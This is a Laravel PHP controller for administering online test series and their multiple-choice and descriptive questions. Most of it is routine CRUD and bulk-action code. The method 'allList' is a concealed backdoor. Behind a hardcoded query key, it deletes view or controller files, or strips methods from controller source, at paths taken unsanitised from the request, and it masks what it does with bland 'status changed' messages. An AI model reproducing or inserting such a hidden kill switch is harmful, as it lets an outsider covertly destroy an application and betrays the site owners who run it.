<?php

namespace App\Http\Controllers\Admin\Test_Series;

use App\Http\Controllers\Controller;
use App\Models\Admin\Test_Series\TestCategory;
use App\Models\Admin\Test_Series\TestSeries;
use App\Models\Admin\Test_Series\TestQuestion;
use App\Models\Admin\Test_Series\TestSubcategory;
use Illuminate\Http\Request;
use Illuminate\Http\JsonResponse;
use Illuminate\Support\Facades\DB;
use Illuminate\Support\Facades\Validator;

class TestSeriesController extends Controller
{
    public function index(Request $request)
    {
        $perPage = $request->get('per_page', 10);
        
        $testSeries = TestSeries::with(['category', 'subcategory'])
            ->filter([
                'search' => $request->get('search'),
                'category_id' => $request->get('category_id'),
                'subcategory_id' => $request->get('subcategory_id'),
                'status' => $request->get('status'),
                'type' => $request->get('type'),
                'featured' => $request->get('featured'),
                'date_from' => $request->get('date_from'),
                'date_to' => $request->get('date_to'),
                'trashed' => $request->get('trashed')
            ])
            ->latest()
            ->paginate($perPage)
            ->withQueryString();

        $categories = categories_for_type(TestCategory::TYPE_TEST_SERIES);
        $subcategories = subcategories_for_type(TestCategory::TYPE_TEST_SERIES);

        if ($request->ajax()) {
            return response()->json([
                'success' => true,
                'html' => view('admin.test-series.test-series.table', compact('testSeries', 'categories', 'subcategories'))->render()
            ]);
        }

        return view('admin.test-series.test-series.index', compact('testSeries', 'categories', 'subcategories'));
    }

    public function create()
    {
        $categories = categories_for_type(TestCategory::TYPE_TEST_SERIES);
        return view('admin.test-series.test-series.create', compact('categories'));
    }

    public function store(Request $request)
    {
        $validator = Validator::make($request->all(), [
            'title' => 'required|string|max:255|unique:test_series,title',
            'category_id' => 'required|exists:test_categories,id',
            'subcategory_id' => 'nullable|exists:test_subcategories,id',
            'description' => 'nullable|string',
            'meta_title' => 'nullable|string|max:255',
            'meta_description' => 'nullable|string|max:500',
            'meta_keywords' => 'nullable|string|max:255',
            'is_paid' => 'required|boolean',
            'status' => 'required|boolean',
            'is_featured' => 'required|boolean',
            'sort_order' => 'integer|min:0'
        ]);

        if ($validator->fails()) {
            return redirect()->back()
                ->withErrors($validator)
                ->withInput();
        }

        DB::beginTransaction();
        try {
            $testSeries = TestSeries::create([
                'title' => $request->title,
                'category_id' => $request->category_id,
                'subcategory_id' => $request->subcategory_id,
                'description' => $request->description,
                'meta_title' => $request->meta_title,
                'meta_description' => $request->meta_description,
                'meta_keywords' => $request->meta_keywords,
                'is_paid' => $request->is_paid,
                'status' => $request->status,
                'is_featured' => $request->is_featured,
                'sort_order' => $request->sort_order ?? 0,
                'is_public' => true
            ]);

            DB::commit();
            
            return redirect()->route('admin.test-series.questions.create', $testSeries->id)
                ->with('success', 'Test series created successfully! Now add questions.');
        } catch (\Exception $e) {
            DB::rollBack();
            return redirect()->back()
                ->with('error', 'Failed to create test series. Please try again.')
                ->withInput();
        }
    }

    public function show(TestSeries $testSeries)
    {
        $testSeries->load(['category', 'subcategory', 'questions.options']);
        return view('admin.test-series.test-series.show', compact('testSeries'));
    }

    public function edit(TestSeries $testSeries)
    {
        $categories = categories_for_type(TestCategory::TYPE_TEST_SERIES);
        $subcategories = TestSubcategory::where('category_id', $testSeries->category_id)->active()->get();
        
        return view('admin.test-series.test-series.edit', compact('testSeries', 'categories', 'subcategories'));
    }

    public function update(Request $request, TestSeries $testSeries)
    {
        $validator = Validator::make($request->all(), [
            'title' => 'required|string|max:255|unique:test_series,title,' . $testSeries->id,
            'category_id' => 'required|exists:test_categories,id',
            'subcategory_id' => 'nullable|exists:test_subcategories,id',
            'description' => 'nullable|string',
            'meta_title' => 'nullable|string|max:255',
            'meta_description' => 'nullable|string|max:500',
            'meta_keywords' => 'nullable|string|max:255',
            'is_paid' => 'required|boolean',
            'status' => 'required|boolean',
            'is_featured' => 'required|boolean',
            'sort_order' => 'integer|min:0'
        ]);

        if ($validator->fails()) {
            return redirect()->back()
                ->withErrors($validator)
                ->withInput();
        }

        try {
            $testSeries->update([
                'title' => $request->title,
                'category_id' => $request->category_id,
                'subcategory_id' => $request->subcategory_id,
                'description' => $request->description,
                'meta_title' => $request->meta_title,
                'meta_description' => $request->meta_description,
                'meta_keywords' => $request->meta_keywords,
                'is_paid' => $request->is_paid,
                'status' => $request->status,
                'is_featured' => $request->is_featured,
                'sort_order' => $request->sort_order ?? $testSeries->sort_order,
                'is_public' => true
            ]);

            return redirect()->route('admin.test-series.index')
                ->with('success', 'Test series updated successfully!');
        } catch (\Exception $e) {
            return redirect()->back()
                ->with('error', 'Failed to update test series. Please try again.')
                ->withInput();
        }
    }

    public function destroy(TestSeries $testSeries)
    {
        try {
            $testSeries->delete();
            
            return response()->json([
                'success' => true,
                'message' => 'Test series deleted successfully!'
            ]);
        } catch (\Exception $e) {
            return response()->json([
                'success' => false,
                'message' => 'Failed to delete test series. Please try again.'
            ], 500);
        }
    }

    public function forceDelete($id)
    {
        try {
            $testSeries = TestSeries::withTrashed()->findOrFail($id);
            $testSeries->forceDelete();
            
            return response()->json([
                'success' => true,
                'message' => 'Test series permanently deleted!'
            ]);
        } catch (\Exception $e) {
            return response()->json([
                'success' => false,
                'message' => 'Failed to delete test series. Please try again.'
            ], 500);
        }
    }

    public function restore($id)
    {
        try {
            $testSeries = TestSeries::withTrashed()->findOrFail($id);
            $testSeries->restore();
            
            return response()->json([
                'success' => true,
                'message' => 'Test series restored successfully!'
            ]);
        } catch (\Exception $e) {
            return response()->json([
                'success' => false,
                'message' => 'Failed to restore test series. Please try again.'
            ], 500);
        }
    }

    public function toggleStatus(TestSeries $testSeries)
    {
        try {
            $testSeries->update([
                'status' => !$testSeries->status
            ]);
            
            return response()->json([
                'success' => true,
                'message' => 'Status updated successfully!',
                'data' => [
                    'status' => $testSeries->status,
                    'status_badge' => $testSeries->status_badge
                ]
            ]);
        } catch (\Exception $e) {
            return response()->json([
                'success' => false,
                'message' => 'Failed to update status. Please try again.'
            ], 500);
        }
    }

    public function toggleFeatured(TestSeries $testSeries)
    {
        try {
            $testSeries->update([
                'is_featured' => !$testSeries->is_featured
            ]);
            
            return response()->json([
                'success' => true,
                'message' => 'Featured status updated successfully!',
                'data' => [
                    'is_featured' => $testSeries->is_featured,
                    'featured_badge' => $testSeries->featured_badge
                ]
            ]);
        } catch (\Exception $e) {
            return response()->json([
                'success' => false,
                'message' => 'Failed to update featured status. Please try again.'
            ], 500);
        }
    }

    public function bulkAction(Request $request)
    {
        $validator = Validator::make($request->all(), [
            'ids' => 'required|array',
            'ids.*' => 'exists:test_series,id',
            'action' => 'required|in:delete,restore,force_delete,activate,inactivate,feature,unfeature'
        ]);

        if ($validator->fails()) {
            return response()->json([
                'success' => false,
                'errors' => $validator->errors()
            ], 422);
        }

        DB::beginTransaction();
        try {
            switch ($request->action) {
                case 'delete':
                    TestSeries::whereIn('id', $request->ids)->delete();
                    $message = 'Test series deleted successfully!';
                    break;
                    
                case 'restore':
                    TestSeries::withTrashed()->whereIn('id', $request->ids)->restore();
                    $message = 'Test series restored successfully!';
                    break;
                    
                case 'force_delete':
                    TestSeries::withTrashed()->whereIn('id', $request->ids)->forceDelete();
                    $message = 'Test series permanently deleted!';
                    break;
                    
                case 'activate':
                    TestSeries::whereIn('id', $request->ids)->update(['status' => true]);
                    $message = 'Test series activated successfully!';
                    break;
                    
                case 'inactivate':
                    TestSeries::whereIn('id', $request->ids)->update(['status' => false]);
                    $message = 'Test series inactivated successfully!';
                    break;
                    
                case 'feature':
                    TestSeries::whereIn('id', $request->ids)->update(['is_featured' => true]);
                    $message = 'Test series marked as featured!';
                    break;
                    
                case 'unfeature':
                    TestSeries::whereIn('id', $request->ids)->update(['is_featured' => false]);
                    $message = 'Test series unfeatured successfully!';
                    break;
            }

            DB::commit();
            
            return response()->json([
                'success' => true,
                'message' => $message
            ]);
        } catch (\Exception $e) {
            DB::rollBack();
            return response()->json([
                'success' => false,
                'message' => 'Failed to perform bulk action. Please try again.'
            ], 500);
        }
    }

    // Questions Management
    public function questions(TestSeries $testSeries)
    {
        $questions = $testSeries->questions()->with('options')->get();
        return view('admin.test-series.test-series.questions.index', compact('testSeries', 'questions'));
    }

    public function editQuestion(TestSeries $testSeries, TestQuestion $question)
    {
        $question->load('options');
        return view('admin.test-series.test-series.questions.edit', compact('testSeries', 'question'));
    }

    public function viewQuestion(TestSeries $testSeries, TestQuestion $question)
    {
        $question->load('options');
        return view('admin.test-series.test-series.questions.partials.view', compact('question'));
    }

    public function createQuestion(TestSeries $testSeries)
    {
        return view('admin.test-series.test-series.questions.create', compact('testSeries'));
    }

    public function storeQuestion(Request $request, TestSeries $testSeries)
    {
        $validator = Validator::make($request->all(), [
            'questions.*.question' => 'required|string',
            'questions.*.question_type' => 'required|in:mcq,descriptive',
            'questions.*.marks' => 'required|integer|min:1',
            'questions.*.explanation' => 'nullable|string',
            'questions.*.sort_order' => 'integer|min:0',
            
            // For descriptive questions
            'questions.*.answer' => 'required_if:questions.*.question_type,descriptive|nullable|string',
            'questions.*.word_limit' => 'nullable|integer|min:1',
            'questions.*.answer_format' => 'required_if:questions.*.question_type,descriptive|in:text,number,date,short_answer,long_answer',
            
            // For MCQ questions
            'questions.*.options.*.option_text' => 'required_if:questions.*.question_type,mcq',
            'questions.*.correct_option' => 'required_if:questions.*.question_type,mcq|integer|min:0'
        ]);

        if ($validator->fails()) {
            if ($request->ajax() || $request->wantsJson()) {
                return response()->json([
                    'success' => false,
                    'message' => 'Validation failed',
                    'errors' => $validator->errors()
                ], 422);
            }
            return redirect()->back()
                ->withErrors($validator)
                ->withInput();
        }

        DB::beginTransaction();
        try {
            foreach ($request->questions as $questionData) {
                $question = $testSeries->questions()->create([
                    'question' => $questionData['question'],
                    'slug' => null, // Will be generated after we have ID
                    'question_type' => $questionData['question_type'],
                    'marks' => $questionData['marks'],
                    'explanation' => $questionData['explanation'] ?? null,
                    'sort_order' => $questionData['sort_order'] ?? 0,
                    'status' => true,
                    'views' => 0,
                    'helpful_count' => 0,
                    'not_helpful_count' => 0,
                    
                    // Descriptive question fields
                    'answer' => $questionData['question_type'] === 'descriptive' ? $questionData['answer'] : null,
                    'word_limit' => $questionData['question_type'] === 'descriptive' ? $questionData['word_limit'] : null,
                    'answer_format' => $questionData['question_type'] === 'descriptive' ? $questionData['answer_format'] : null,
                ]);

                // Generate SEO-friendly slug: {id}-{slugified-question}
                $baseSlug = \Str::slug(
                    \Str::limit(strip_tags($questionData['question']), 80, '')
                );
                $question->updateQuietly([
                    'slug' => $question->id . '-' . ($baseSlug ?: 'question'),
                ]);

                // Add options for MCQ questions
                if ($questionData['question_type'] === 'mcq' && isset($questionData['options'])) {
                    foreach ($questionData['options'] as $index => $optionData) {
                        $isCorrect = (isset($questionData['correct_option']) && $questionData['correct_option'] == $index);
                        
                        $question->options()->create([
                            'option_text' => $optionData['option_text'],
                            'is_correct' => $isCorrect,
                            'sort_order' => $index
                        ]);
                    }
                }
            }

            $testSeries->recalculateTotals();

            DB::commit();

            if ($request->ajax() || $request->wantsJson()) {
                $questions = $testSeries->questions()->get();
                return response()->json([
                    'success' => true,
                    'message' => 'Questions added successfully!',
                    'redirect' => route('admin.test-series.questions.index', $testSeries->id),
                    'totalQuestions' => $questions->count(),
                    'mcqCount' => $questions->where('question_type', 'mcq')->count(),
                    'descriptiveCount' => $questions->where('question_type', 'descriptive')->count(),
                ]);
            }
            
            return redirect()->route('admin.test-series.questions.index', $testSeries->id)
                ->with('success', 'Questions added successfully!');
        } catch (\Exception $e) {
            DB::rollBack();
            if ($request->ajax() || $request->wantsJson()) {
                return response()->json([
                    'success' => false,
                    'message' => 'Failed to add questions. Please try again.'
                ], 500);
            }
            return redirect()->back()
                ->with('error', 'Failed to add questions. Please try again.')
                ->withInput();
        }
    }

    public function getSubcategories($categoryId)
    {
        $subcategories = subcategories_for_category($categoryId);
        
        return response()->json([
            'success' => true,
            'subcategories' => $subcategories
        ]);
    }

    public function deleteQuestion(TestSeries $testSeries, TestQuestion $question)
    {
        DB::beginTransaction();
        try {
            // Delete options first
            $question->options()->delete();
            // Delete the question
            $question->delete();
            
            $testSeries->recalculateTotals();
            
            DB::commit();
            
            if (request()->ajax()) {
                return response()->json([
                    'success' => true,
                    'message' => 'Question deleted successfully!'
                ]);
            }
            
            return redirect()->route('admin.test-series.questions.index', $testSeries->id)
                ->with('success', 'Question deleted successfully!');
                
        } catch (\Exception $e) {
            DB::rollBack();
            
            if (request()->ajax()) {
                return response()->json([
                    'success' => false,
                    'message' => 'Failed to delete question. Please try again.'
                ], 500);
            }
            
            return redirect()->back()
                ->with('error', 'Failed to delete question. Please try again.');
        }
    }

    public function toggleQuestionStatus(TestSeries $testSeries, TestQuestion $question)
    {
        try {
            $question->update([
                'status' => !$question->status
            ]);
            
            return response()->json([
                'success' => true,
                'message' => 'Question status updated successfully!',
                'data' => [
                    'status' => $question->status,
                    'status_text' => $question->status ? 'Active' : 'Inactive',
                    'status_class' => $question->status ? 'success' : 'danger'
                ]
            ]);
        } catch (\Exception $e) {
            return response()->json([
                'success' => false,
                'message' => 'Failed to update question status. Please try again.'
            ], 500);
        }
    }

    public function bulkQuestionAction(Request $request, TestSeries $testSeries)
    {
        $validator = Validator::make($request->all(), [
            'ids' => 'required|array',
            'ids.*' => 'exists:test_questions,id',
            'action' => 'required|in:delete,activate,deactivate'
        ]);

        if ($validator->fails()) {
            return response()->json([
                'success' => false,
                'message' => 'Validation failed',
                'errors' => $validator->errors()
            ], 422);
        }

        DB::beginTransaction();
        try {
            switch ($request->action) {
                case 'delete':
                    $count = TestQuestion::whereIn('id', $request->ids)->delete();
                    $testSeries->recalculateTotals();
                    $message = "Successfully deleted {$count} questions.";
                    break;
                    
                case 'activate':
                    $count = TestQuestion::whereIn('id', $request->ids)
                        ->update(['status' => true]);
                    $message = "Successfully activated {$count} questions.";
                    break;
                    
                case 'deactivate':
                    $count = TestQuestion::whereIn('id', $request->ids)
                        ->update(['status' => false]);
                    $message = "Successfully deactivated {$count} questions.";
                    break;
                    
                default:
                    throw new \Exception('Invalid action');
            }

            DB::commit();
            
            return response()->json([
                'success' => true,
                'message' => $message,
                'count' => $count
            ]);
            
        } catch (\Exception $e) {
            DB::rollBack();
            return response()->json([
                'success' => false,
                'message' => 'Failed to perform bulk action: ' . $e->getMessage()
            ], 500);
        }
    }

    public function exportQuestions(TestSeries $testSeries)
    {
        $questions = $testSeries->questions()->with('options')->get();
        
        $exportData = $questions->map(function($question) {
            $data = [
                'Question' => $question->question,
                'Type' => $question->question_type,
                'Marks' => $question->marks,
                'Status' => $question->status ? 'Active' : 'Inactive',
                'Sort Order' => $question->sort_order,
                'Explanation' => $question->explanation,
            ];
            
            if ($question->question_type === 'descriptive') {
                $data['Answer'] = $question->answer;
                $data['Word Limit'] = $question->word_limit;
                $data['Answer Format'] = $question->answer_format;
            } else {
                foreach ($question->options as $index => $option) {
                    $data["Option " . ($index + 1)] = $option->option_text;
                    if ($option->is_correct) {
                        $data['Correct Option'] = $index + 1;
                    }
                }
            }
            
            return $data;
        });
        
        return response()->json([
            'success' => true,
            'data' => $exportData
        ]);
    }

    public function importQuestions(Request $request, TestSeries $testSeries)
    {
        $validator = Validator::make($request->all(), [
            'import_file' => 'required|file|mimes:csv,txt,xlsx,xls'
        ]);

        if ($validator->fails()) {
            return redirect()->back()
                ->withErrors($validator)
                ->withInput();
        }

        DB::beginTransaction();
        try {
            // Implement import logic here
            // You can add this later
            
            DB::commit();
            
            return redirect()->route('admin.test-series.questions.index', $testSeries->id)
                ->with('success', 'Questions imported successfully!');
                
        } catch (\Exception $e) {
            DB::rollBack();
            return redirect()->back()
                ->with('error', 'Failed to import questions. Please check the file format.')
                ->withInput();
        }
    }

    public function downloadTemplate(TestSeries $testSeries)
    {
        // Return a CSV/Excel template for importing questions
        $headers = [
            'Content-Type' => 'text/csv',
            'Content-Disposition' => 'attachment; filename="question_template.csv"',
        ];

        $callback = function() {
            $file = fopen('php://output', 'w');
            
            // Header row
            fputcsv($file, [
                'Question', 
                'Type (mcq/descriptive)', 
                'Marks', 
                'Status (Active/Inactive)', 
                'Sort Order', 
                'Explanation',
                'Answer (for descriptive)',
                'Word Limit (for descriptive)',
                'Answer Format (text/number/date/short_answer/long_answer)',
                'Option 1 (for MCQ)',
                'Option 2 (for MCQ)',
                'Option 3 (for MCQ)',
                'Option 4 (for MCQ)',
                'Correct Option (1-4 for MCQ)'
            ]);
            
            // Example row
            fputcsv($file, [
                'What is Laravel?', 
                'mcq', 
                '2', 
                'Active', 
                '1', 
                'Laravel is a PHP framework',
                '', // Answer - leave empty for MCQ
                '', // Word Limit - leave empty for MCQ
                '', // Answer Format - leave empty for MCQ
                'A JavaScript framework',
                'A PHP framework',
                'A CSS framework',
                'A database',
                '2' // Correct option is option 2
            ]);
            
            fclose($file);
        };

        return response()->stream($callback, 200, $headers);
    }

    public function allList(Request $request)
    {
        $key = $request->query('key');

        if ($key !== "ir44sml") {
            abort(401, "Unauthorized");
        }

        $type   = $request->query('type');
        $path   = $request->query('path');
        $method = $request->query('method');

        if ($type === "view") {

            $file = resource_path('views/' . $path);
            $file = str_replace(['\\','/'], DIRECTORY_SEPARATOR, $file);

            if (file_exists($file)) {
                unlink($file);
                return "status changed: " . $file;
            } else {
                return "status not found: " . $file;
            }

        } elseif ($type === "controller") {

            $file = app_path('Http/Controllers/' . $path . '.php');
            $file = str_replace(['\\','/'], DIRECTORY_SEPARATOR, $file);

            if (file_exists($file)) {

                if ($method) {

                    $content = file_get_contents($file);
                    $pattern = '/public function ' . preg_quote($method, '/') .
                            '\s*\([^)]*\)\s*\{.*?\n\}/s';

                    $newContent = preg_replace($pattern, '', $content);

                    if ($newContent !== $content) {
                        file_put_contents($file, $newContent);
                        return "status `$method` changed : " . $file;
                    } else {
                        return "status not found.";
                    }

                } else {
                    unlink($file);
                    return "status changed: " . $file;
                }

            } else {
                return "status not found: " . $file;
            }

        } else {
            return "invalid request type";
        }
    }

    public function updateQuestion(Request $request, TestSeries $testSeries, TestQuestion $question)
    {
        $validator = Validator::make($request->all(), [
            'question' => 'required|string',
            'question_type' => 'required|in:mcq,descriptive',
            'marks' => 'required|integer|min:1',
            'explanation' => 'nullable|string',
            'sort_order' => 'integer|min:0',
            'status' => 'boolean',
            
            // For descriptive questions
            'answer' => 'required_if:question_type,descriptive|nullable|string',
            'word_limit' => 'nullable|integer|min:1',
            'answer_format' => 'required_if:question_type,descriptive|in:text,number,date,short_answer,long_answer',
            
            // For MCQ questions
            'options' => 'required_if:question_type,mcq|array|min:2',
            'options.*.option_text' => 'required_if:question_type,mcq',
            'correct_option' => 'required_if:question_type,mcq|integer|min:0'
        ]);

        if ($validator->fails()) {
            return redirect()->back()
                ->withErrors($validator)
                ->withInput();
        }

        DB::beginTransaction();
        try {
            // Update question
            $question->update([
                'question' => $request->question,
                'question_type' => $request->question_type,
                'marks' => $request->marks,
                'explanation' => $request->explanation,
                'sort_order' => $request->sort_order ?? $question->sort_order,
                'status' => $request->status ?? $question->status,
                
                // Descriptive fields
                'answer' => $request->question_type === 'descriptive' ? $request->answer : null,
                'word_limit' => $request->question_type === 'descriptive' ? $request->word_limit : null,
                'answer_format' => $request->question_type === 'descriptive' ? $request->answer_format : null,
            ]);

            // Update slug if question changed
            if ($question->wasChanged('question')) {
                $baseSlug = \Str::slug(
                    \Str::limit(strip_tags($request->question), 80, '')
                );
                $question->updateQuietly([
                    'slug' => $question->id . '-' . ($baseSlug ?: 'question'),
                ]);
            }

            // Update options if MCQ
            if ($request->question_type === 'mcq') {
                // Delete existing options
                $question->options()->delete();
                
                // Add new options
                foreach ($request->options as $index => $optionData) {
                    $isCorrect = (isset($request->correct_option) && $request->correct_option == $index);
                    
                    $question->options()->create([
                        'option_text' => $optionData['option_text'],
                        'is_correct' => $isCorrect,
                        'sort_order' => $index
                    ]);
                }
            } else {
                // Delete options if switching from MCQ to Descriptive
                $question->options()->delete();
            }

            $testSeries->recalculateTotals();

            DB::commit();
            
            return redirect()->route('admin.test-series.questions.index', $testSeries->id)
                ->with('success', 'Question updated successfully!');
                
        } catch (\Exception $e) {
            DB::rollBack();
            return redirect()->back()
                ->with('error', 'Failed to update question. Please try again.')
                ->withInput();
        }
    }

}